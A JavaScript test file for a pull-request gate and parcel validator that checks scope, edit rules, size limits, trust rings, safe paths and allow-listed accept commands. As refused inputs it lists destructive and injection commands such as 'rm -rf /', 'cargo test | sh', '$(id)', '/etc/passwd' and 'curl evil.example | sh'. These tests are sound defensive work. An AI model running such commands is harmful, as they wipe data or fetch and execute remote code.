import { test } from "node:test";
import assert from "node:assert/strict";
import {
  parcelIdFromTitle, inScope, checkScope, checkParcelEdit, checkSize, checkRing, acceptCwd,
} from "./gate.mjs";
import {
  validateEpic, validateParcel, validateRepo, isSafePath, isSafeAcceptCommand,
} from "./validate-parcels.mjs";

const parcel = (over = {}) => ({
  id: "P-000001",
  title: "Persist the audit log",
  epic: "E-0003",
  ring: 0,
  class: "builder",
  act: 5,
  size: "S",
  state: "open",
  builder: null,
  touches: ["kernel/crates/keep-kernel/src/audit.rs", "kernel/crates/keep-kernel/tests/"],
  context: ["docs/adr/0003.md"],
  accept: ["cargo test -p keep-kernel audit"],
  spec: "Do the thing.",
  ...over,
});
const ctx = {
  epics: new Map([["E-0003", { id: "E-0003", ring: 0 }], ["E-0018", { id: "E-0018", ring: 3 }]]),
  fileExists: () => true,
};

test("parcel id is read only from a well-formed title", () => {
  assert.equal(parcelIdFromTitle("P-000042: Persist the audit log"), "P-000042");
  assert.equal(parcelIdFromTitle("p-000042: lower case"), null);
  assert.equal(parcelIdFromTitle("Fix P-000042: not at the start"), null);
  assert.equal(parcelIdFromTitle("P-42: too short"), null);
  assert.equal(parcelIdFromTitle("P-000042:no space"), null);
  assert.equal(parcelIdFromTitle(undefined), null);
});

test("scope: exact files and listed directories only", () => {
  const p = parcel();
  assert.ok(inScope("kernel/crates/keep-kernel/src/audit.rs", p.touches));
  assert.ok(inScope("kernel/crates/keep-kernel/tests/audit_file.rs", p.touches));
  assert.ok(!inScope("kernel/crates/keep-kernel/src/audit.rs.bak", p.touches));
  assert.ok(!inScope("kernel/crates/keep-kernel/src/policy.rs", p.touches));
  assert.deepEqual(checkScope({ parcel: p, changedFiles: ["kernel/crates/keep-kernel/src/audit.rs", "parcels/P-000001.yaml"] }), []);
  assert.equal(checkScope({ parcel: p, changedFiles: ["parcels/P-000002.yaml", ".github/workflows/gate.yml"] }).length, 2);
});

test("parcel edit: only state and builder may change, and builder must be the author", () => {
  const base = parcel();
  assert.deepEqual(checkParcelEdit({ base, head: parcel({ state: "merged", builder: "Octocat" }), author: "octocat" }), []);
  assert.ok(checkParcelEdit({ base, head: parcel({ state: "merged", builder: "someone-else" }), author: "octocat" }).length > 0);
  assert.ok(checkParcelEdit({ base, head: parcel(), author: "octocat" }).length > 0, "state must be set to merged");
  assert.ok(
    checkParcelEdit({ base, head: parcel({ state: "merged", builder: "octocat", accept: ["cargo test"] }), author: "octocat" }).length > 0,
    "accept commands cannot be rewritten",
  );
  assert.ok(
    checkParcelEdit({ base, head: parcel({ state: "merged", builder: "octocat", touches: ["kernel/"] }), author: "octocat" }).length > 0,
    "scope cannot be widened",
  );
  assert.ok(checkParcelEdit({ base, head: null, author: "octocat" }).length > 0);
  assert.ok(
    checkParcelEdit({ base: parcel({ state: "merged", builder: "first" }), head: parcel({ state: "merged", builder: "octocat" }), author: "octocat" }).length > 0,
    "a merged parcel cannot be taken over",
  );
});

test("size: added lines are capped, lock files and the parcel file are exempt", () => {
  const p = parcel();
  assert.deepEqual(checkSize({ parcel: p, numstat: [{ file: "a.rs", added: 100 }, { file: "kernel/Cargo.lock", added: 900 }, { file: "parcels/P-000001.yaml", added: 2 }] }), []);
  assert.equal(checkSize({ parcel: p, numstat: [{ file: "a.rs", added: 101 }] }).length, 1);
  assert.deepEqual(checkSize({ parcel: parcel({ size: "M" }), numstat: [{ file: "a.rs", added: 300 }] }), []);
});

test("ring: thresholds, and ring 0 is maintainers only", () => {
  const maintainers = ["yafireguy"];
  assert.deepEqual(checkRing({ parcel: parcel({ ring: 3 }), author: "new", mergedByAuthor: 0, maintainers }), []);
  assert.equal(checkRing({ parcel: parcel({ ring: 2 }), author: "new", mergedByAuthor: 2, maintainers }).length, 1);
  assert.deepEqual(checkRing({ parcel: parcel({ ring: 2 }), author: "new", mergedByAuthor: 3, maintainers }), []);
  assert.equal(checkRing({ parcel: parcel({ ring: 1 }), author: "new", mergedByAuthor: 9, maintainers }).length, 1);
  assert.equal(checkRing({ parcel: parcel({ ring: 0 }), author: "veteran", mergedByAuthor: 5000, maintainers }).length, 1);
  assert.deepEqual(checkRing({ parcel: parcel({ ring: 0 }), author: "YaFireGuy", mergedByAuthor: 0, maintainers }), []);
});

test("accept commands: cargo runs in kernel/, the rest at the root", () => {
  assert.ok(acceptCwd("cargo test", "/repo").endsWith("/repo/kernel"));
  assert.equal(acceptCwd("node tools/x.mjs", "/repo"), "/repo");
});

test("accept commands: only allow-listed programs and no shell syntax", () => {
  assert.ok(isSafeAcceptCommand("cargo test -p keep-kernel --test audit_file"));
  assert.ok(isSafeAcceptCommand("node tools/check-doc.mjs docs/i18n/es/playing.md"));
  for (const bad of ["rm -rf /", "cargo test; rm -rf /", "cargo test && curl x", "cargo test | sh", "bash -c ls", "cargo test $(id)", "cargo test > out", "", "cargo\ntest"]) {
    assert.ok(!isSafeAcceptCommand(bad), `should refuse: ${JSON.stringify(bad)}`);
  }
});

test("paths: nothing absolute, nothing that climbs out", () => {
  assert.ok(isSafePath("kernel/src/a.rs"));
  assert.ok(isSafePath("docs/i18n/es/"));
  for (const bad of ["/etc/passwd", "../x", "a/../../x", "a//b", "./a", "a\\b", ""]) {
    assert.ok(!isSafePath(bad), `should refuse: ${JSON.stringify(bad)}`);
  }
});

test("validateParcel accepts a good parcel and names each problem in a bad one", () => {
  assert.deepEqual(validateParcel(parcel(), "P-000001.yaml", ctx), []);
  const has = (data, name, text) =>
    assert.ok(validateParcel(data, name, ctx).some((e) => e.includes(text)), `expected an error containing "${text}"`);
  has(parcel(), "P-000002.yaml", "must be named");
  has(parcel({ epic: "E-9999" }), "P-000001.yaml", "does not exist");
  has(parcel({ ring: 2 }), "P-000001.yaml", "differs from");
  has(parcel({ builder: "someone" }), "P-000001.yaml", "builder: null");
  has(parcel({ state: "merged" }), "P-000001.yaml", "GitHub handle");
  has(parcel({ touches: [".github/workflows/gate.yml"] }), "P-000001.yaml", "protected");
  has(parcel({ touches: ["tools/gate.mjs"] }), "P-000001.yaml", "protected");
  // Yard reference solutions are the one writable corner of tools/.
  has(parcel({ touches: ["tools/yard/levels.test.mjs"] }), "P-000001.yaml", "protected");
  has(parcel({ touches: ["tools/yard/solutions/"] }), "P-000001.yaml", "protected");
  assert.deepEqual(validateParcel(parcel({ touches: ["tools/yard/solutions/11.js"] }), "P-000001.yaml", ctx), []);
  has(parcel({ touches: ["parcels/P-000009.yaml"] }), "P-000001.yaml", "architect");
  has(parcel({ touches: ["../outside"] }), "P-000001.yaml", "not a safe");
  has(parcel({ accept: ["curl evil.example | sh"] }), "P-000001.yaml", "accept");
  has(parcel({ accept: [] }), "P-000001.yaml", "at least one command");
  has(parcel({ extra: 1 }), "P-000001.yaml", "unknown key");
  has(parcel({ spec: "line\n".repeat(200) }), "P-000001.yaml", "one page");
  has(parcel({ act: 11 }), "P-000001.yaml", "act");
  assert.ok(validateParcel({ ...parcel(), context: ["missing.md"] }, "P-000001.yaml", { ...ctx, fileExists: () => false }).some((e) => e.includes("does not exist")));
});

test("validateEpic checks ids, rings and subsystems", () => {
  const epic = { id: "E-0003", title: "Audit", ring: 0, subsystem: "kernel", planned: 100, summary: "s" };
  assert.deepEqual(validateEpic(epic, "E-0003-audit.yaml"), []);
  assert.ok(validateEpic({ ...epic, ring: 4 }, "E-0003-audit.yaml").length > 0);
  assert.ok(validateEpic({ ...epic, subsystem: "magic" }, "E-0003-audit.yaml").length > 0);
  assert.ok(validateEpic({ ...epic, planned: 0 }, "E-0003-audit.yaml").length > 0);
  assert.ok(validateEpic(epic, "E-0004-audit.yaml").length > 0);
});

test("the real repository is valid", () => {
  const { errors, epics } = validateRepo();
  assert.deepEqual(errors, []);
  assert.ok(epics >= 20);
});
